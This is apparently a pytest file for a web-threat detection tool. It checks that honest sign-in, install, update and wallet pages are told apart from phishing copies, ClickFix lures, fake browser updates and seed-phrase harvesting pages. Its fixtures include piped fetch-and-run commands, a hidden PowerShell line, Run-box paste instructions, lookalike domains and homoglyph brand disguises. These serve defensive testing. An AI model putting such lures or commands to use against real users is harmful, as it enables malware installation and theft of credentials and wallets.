"""Honest pages that once came out as attacks, next to the attacks that they look like."""

from __future__ import annotations

import html
import json

import pytest

from socbox.analyzers.page_content import PageContentAnalyzer
from socbox.brands import brand_words, owned_by_brand, plain, unmix
from socbox.commands import hides, runs_command
from socbox.config import load_config
from socbox.detectors import aitm, malware, oauth, phishing
from socbox.visit import Request, Screen, Visit

CONFIG = load_config()
LOGIN = "<form><input name=email type=email><input type=password></form>"
MS_LOGIN = (
    '<title>Sign in to your account</title><img alt="{logo}" src=a.png><script>$Config={{'
    '"urlPost":"https://{host}/11111111-2222-3333-4444-555555555555/login","sFT":"x","sCtx":"y",'
    '"sFTName":"flowToken","urlGetCredentialType":"https://{host}/common/GetCredentialType"}};'
    "</script><input type=email name=loginfmt id=i0116><input type=password name=passwd id=i0118>"
    "<input type=submit id=idSIButton9>"
)
HIDDEN = "Our team has worked with customers in many regions for years. " * 40


def grade(
    page: str, url: str = "https://site-demo.com/", *, new: str = "", headers: dict | None = None,
    text: str = "", **visit,
) -> str:
    """Return "proof", "hint" or "" for a page, over all detectors."""
    answers = [Request("GET", url, "document", status=200, headers=headers or {})]
    record = Visit(url, [Screen("", url, "", page, text=text)], hops=answers, **visit)
    facts = PageContentAnalyzer().read(record.screens[0], record, CONFIG)
    facts.new_domain = new
    found = [e for d in (aitm, oauth, phishing, malware) for e in d.detect(record, [facts], CONFIG)]
    return "proof" if any(e.proof for e in found) else "hint" if found else ""


def copy(command: str) -> str:
    code = html.escape(f"navigator.clipboard.writeText({json.dumps(command)})")
    return f'<button onclick="{code}">Copy</button>'


# --- Sign-in pages ----------------------------------------------------------------------

FRONT = {"x-azure-ref": "20261229T1", "x-ms-ests-server": "2.1.1 - EUS ProdSlices"}


@pytest.mark.parametrize("logo, path, headers, new, result", [
    ("Harbor Dental", "/11111111-2222-3333-4444-555555555555/oauth2/v2.0/authorize", FRONT, "", ""),
    ("Harbor Dental", "/x/oauth2/v2.0/authorize", FRONT, "registered 4 days ago", "hint"),
    ("Harbor Dental", "/x/oauth2/v2.0/authorize", {"x-azure-ref": "1"}, "", "hint"),
    # Attacks: a copy of the page, a copy behind the same front, and a relay
    ("Harbor Dental", "/login", {}, "", "proof"),
    ("Microsoft", "/login", {"x-azure-ref": "1"}, "", "proof"),
    ("Harbor Dental", "/common/oauth2/v2.0/authorize", FRONT, "", "proof"),
])
def test_a_companys_own_address_for_entra(logo, path, headers, new, result) -> None:
    host = "login.harbor-dental.com"
    page = MS_LOGIN.format(logo=logo, host=host)
    assert grade(page, f"https://{host}{path}", headers=headers, new=new) == result


@pytest.mark.parametrize("host, real", [
    ("login.windows.net", True), ("sts.windows.net", True), ("login.chinacloudapi.cn", True),
    ("login.microsoftonline.de", True), ("login.microsoftonline.us", True),
    ("autologon.microsoftazuread-sso.com", True), ("login.microsoftonline-p.com", True),
    # Strangers can have these
    ("login.web.core.windows.net", False), ("evil.login.windows.net", False),
    ("evil.chinacloudapi.cn", False), ("login.microsoftonline-p.com.evil-demo.net", False),
])
def test_all_sign_in_hosts_of_microsoft(host, real) -> None:
    page = MS_LOGIN.format(logo="Microsoft", host=host)
    assert owned_by_brand(host, CONFIG) is real
    path = "/common/oauth2/authorize"
    assert grade(page, f"https://{host}{path}") == ("" if real else "proof")
    if real and host.endswith("windows.net"):
        consent = f"{path}?redirect_uri=https://reader-app.com/cb&scope=Mail.Read"
        assert grade(page, f"https://{host}{consent}") == "hint"


@pytest.mark.parametrize("title, host, new, result", [
    ("Steam Cleaning Leeds", "steamcleaning.co.uk", "", ""),
    ("Apple Orchard Farm", "www.appleorchardfarm.com", "", ""),
    ("Kraken Rum", "krakenrum.com", "", ""),
    ("Chase Elliott", "chaseelliott.com", "", ""),
    ("Kraken Rum", "krakenrum.com", "registered 4 days ago", ""),
    ("Kraken.io | Log in", "kraken.io", "", "hint"),
    ("Microsoft 365", "microsoft365.harbor-dental.com", "", "hint"),
    # Attacks
    ("Steam", "steam-login.com", "", "proof"), ("Kraken Login", "kraken-support.net", "", "proof"),
    ("PayPal Kundenbereich", "paypal-kundenbereich.com", "", "proof"),
    ("PayPal", "paypalsecure.com", "", "proof"),
    ("Microsoft 365", "microsoft365.pages.dev", "", "proof"),
    ("Chase Online", "secure-chase.com", "registered 4 days ago", "proof"),
    ("Netflix", "netflix-abc.com", "", "proof"),
])
def test_a_brands_name_in_another_name(title, host, new, result) -> None:
    page = f"<title>{title}</title><h1>{title}</h1><p>Welcome back. Please log in.</p>{LOGIN}"
    assert grade(page, f"https://{host}/", new=new) == result


@pytest.mark.parametrize("host, result", [
    ("sso.cto-group.com", "hint"), ("sso.workspace-portal.com", "proof"),
    ("contoso.okta-login.com", "proof"),
])
def test_okta_under_an_acronym(host, result) -> None:
    page = (
        "<title>Contoso - Sign In</title><script>var oktaData={}</script><div id=okta-sign-in>"
        "<input name=identifier><input type=password></div>"
    )
    for headers in ({}, {"x-okta-request-id": "1"}):
        assert grade(page, f"https://{host}/", new="registered 9 days ago", headers=headers) == (
            result)


# --- Commands to copy -------------------------------------------------------------------

UNIX, WINDOWS = "curl -fsSL https://get.tool-cdn.io/i.sh | sh", "irm https://get.tool-cdn.io/i.ps1|iex"
GUIDE = "<h1>Install Tool</h1><p>Complete these steps. Open a terminal, paste, press Enter.</p>"
RUN_BOX = "<p>Press Windows + R, press Ctrl + V, press Enter</p>"


@pytest.mark.parametrize("page, result", [
    (f"{GUIDE}<pre>{UNIX}</pre>{copy(UNIX)}<footer>This site is protected by reCAPTCHA and the "
     "Google Privacy Policy applies.</footer>", ""),
    (f"{GUIDE}<pre>{UNIX}</pre>{copy(UNIX)}{copy(WINDOWS)}", ""),
    (f"{GUIDE}<pre>{UNIX}</pre>{copy('irm https://other-cdn.io/i.ps1|iex')}", "hint"),
    (f"{GUIDE}<pre>brew install tool</pre>{copy(WINDOWS)}", "hint"),
    (f"{GUIDE}{copy(WINDOWS)}", "hint"),
    # Attacks
    (f"{GUIDE}<pre>{UNIX}</pre>{copy('powershell -w hidden -c ' + WINDOWS)}", "proof"),
    (f"<h1>Verify you are human</h1>{GUIDE}<pre>{UNIX}</pre>{copy(UNIX)}", "proof"),
    (f"<h1>Complete the CAPTCHA</h1>{RUN_BOX}", "proof"),
    (f"<h1>Audio problem</h1>{RUN_BOX}{copy(WINDOWS)}", "proof"),
])
def test_install_guides_and_clickfix(page, result) -> None:
    assert grade(page) == result


@pytest.mark.parametrize("gap", [" " * 10_001, "\n" * 10_001, "\u200b" * 10_001])
def test_a_gap_does_not_hide_a_command(gap) -> None:
    command = f"{gap}powershell -c lab"
    assert runs_command(command) and hides(command)
    assert grade(f"<h1>Audio problem</h1>{RUN_BOX}{copy(command)}") == "proof"
    # The recording of the clipboard ends before the command.
    assert grade(f"<h1>Audio problem</h1>{RUN_BOX}", clipboard=[command[:10_000]]) == "proof"


def test_indented_code_is_no_gap() -> None:
    code = "".join(f"\n{' ' * 24}run_{n}()" for n in range(400))
    assert not hides(code)
    assert grade(f"<h1>Example</h1><pre>{code}</pre>", clipboard=[code]) == ""


# --- Updates and wallets ------------------------------------------------------------------

@pytest.mark.parametrize("page, new, result", [
    ("<h1>LaserJet drivers</h1><p>For Windows 11. If the driver is out of date, install this one. "
     "The manual is a PDF.</p><a href=/LJ_Driver.exe>Get</a>", "", ""),
    ("<h1>Support</h1><p>If your browser is out of date, pages look odd.</p>"
     "<a href=/Acme.exe>Get</a>", "", ""),
    ("<title>Zoom add-in by Acme</title><p>New version available</p><a href=/Setup.exe>Get</a>",
     "", ""),
    ("<h1>Your browser is out of date</h1><a href=/patch_81.exe>Update</a>", "", "hint"),
    # Attacks
    ("<h1>Your browser is out of date</h1><a href=/patch_81.exe>Update</a>", "4 days ago", "proof"),
    ("<h1>You use an older version of Chrome</h1><a href=/patch_81.exe>Update</a>", "", "proof"),
    ("<h1>Update Microsoft Teams</h1><p>Your version is out of date.</p><a href=/a7.msi>Get</a>",
     "", "proof"),
])
def test_updates(page, new, result) -> None:
    assert grade(page, new=new) == result


FIELD = "<textarea name=phrase placeholder='Recovery phrase'></textarea>"
WORDS = "".join(f"<input placeholder='Word {n + 1}'>" for n in range(12))


@pytest.mark.parametrize("page, url, result", [
    ("<title>BIP39 tool</title><p>Mnemonic code converter. Validate a seed phrase. Works offline, "
     f"no support. Upgrade your browser if it fails.</p>{FIELD}", "https://tools.github.io/",
     "hint"),
    ("<title>Lumen Wallet</title><h1>Import wallet</h1><p>Enter your secret recovery phrase. "
     f"Need support? Never share it.</p>{FIELD}", "https://app.lumen-demo.com/", "hint"),
    ("<title>First Bank</title><p>Enter your secret word to upgrade your wallet of cards</p>"
     "<input name=secret_word>", "https://bank-demo.com/", ""),
    ("<title>Order form</title><p>Print your backup phrase on steel. Support: call us.</p>"
     + "".join(f"<input name={n}>" for n in "abcdefghijklmnop"), "https://steel-demo.com/", ""),
    ("<title>Blog</title><p>What a seed phrase is</p><input placeholder='Search phrase'>"
     "<input type=password placeholder=Passphrase>", "https://blog-demo.com/", ""),
    # Attacks
    (f"<title>Fix</title><p>Rectify your wallet. Enter the seed phrase.</p>{FIELD}",
     "https://a-demo.com/", "proof"),
    (f"<title>Portal</title><p>Your wallet is suspended. Recovery phrase:</p>{WORDS}",
     "https://a-demo.com/", "proof"),
    (f"<title>MetaMask</title><h1>MetaMask</h1><p>Enter your secret recovery phrase</p>{WORDS}",
     "https://a-demo.com/", "proof"),
    (f"<h1>Restore wallet</h1><p>12-word secret recovery phrase</p>{'<input>' * 12}",
     "https://a-demo.com/", "hint"),
])
def test_the_words_of_a_wallet(page, url, result) -> None:
    assert grade(page, url) == result


# --- Disguises -----------------------------------------------------------------------------

CLICKFIX = "<h1>Verify you are human</h1>" + RUN_BOX
DEVICE = (
    "<p>View your document. Enter the code.</p><b>CSGRQPXL9</b>"
    "<a href='https://microsoft.com/devicelogin'>Continue</a>"
)
UPDATE = "<h1>Your Chrome is out of date</h1><a href=/ChromeUpdate.exe>Update</a>"


@pytest.mark.parametrize("page", [CLICKFIX, DEVICE, UPDATE])
def test_hidden_text_does_not_make_an_article(page) -> None:
    assert grade(page) == "proof"
    assert grade(f"{page}<div style='opacity:0'>{HIDDEN}</div>") == "proof"
    # A style sheet hides it, so only the browser knows.
    assert grade(f"{page}<div class=x>{HIDDEN}</div>", text=PageContentAnalyzer().read(
        Screen("", "https://a-demo.com/", "", page), Visit(""), CONFIG).text) == "proof"
    assert grade(f"{page}<p>{HIDDEN}</p>") == ""


@pytest.mark.parametrize("name", [
    "Micro&shy;soft", "Micro\u200bsoft", "Micr\u043es\u043eft", "\u039cicr\u03bfsoft",
    "\U0001d40cicrosoft",
])
def test_a_disguised_brand(name) -> None:
    page = f"<title>Sign in</title><img alt='{name}'><h1>Sign in</h1>{LOGIN}"
    assert grade(page) == "proof"
    lure = CLICKFIX.replace("human", "hum\u0430n").replace("Windows", "Win&shy;dows")
    assert grade(lure) == "proof"


def test_real_cyrillic_and_greek_stay() -> None:
    known = brand_words(CONFIG)
    russian = "\u0420\u0435\u0441\u0442\u043e\u0440\u0430\u043d \u0441\u043e\u0440"
    for text in (russian, "\u03c4\u03bf \u03bd\u03b5\u03c1\u03cc"):
        assert unmix(text, known) == text
    assert plain("\u0430\u0440\u0440\u04cf\u0435", known) == "apple"
    assert grade(f"<title>{russian}</title><p>{russian}</p>{LOGIN}") == ""
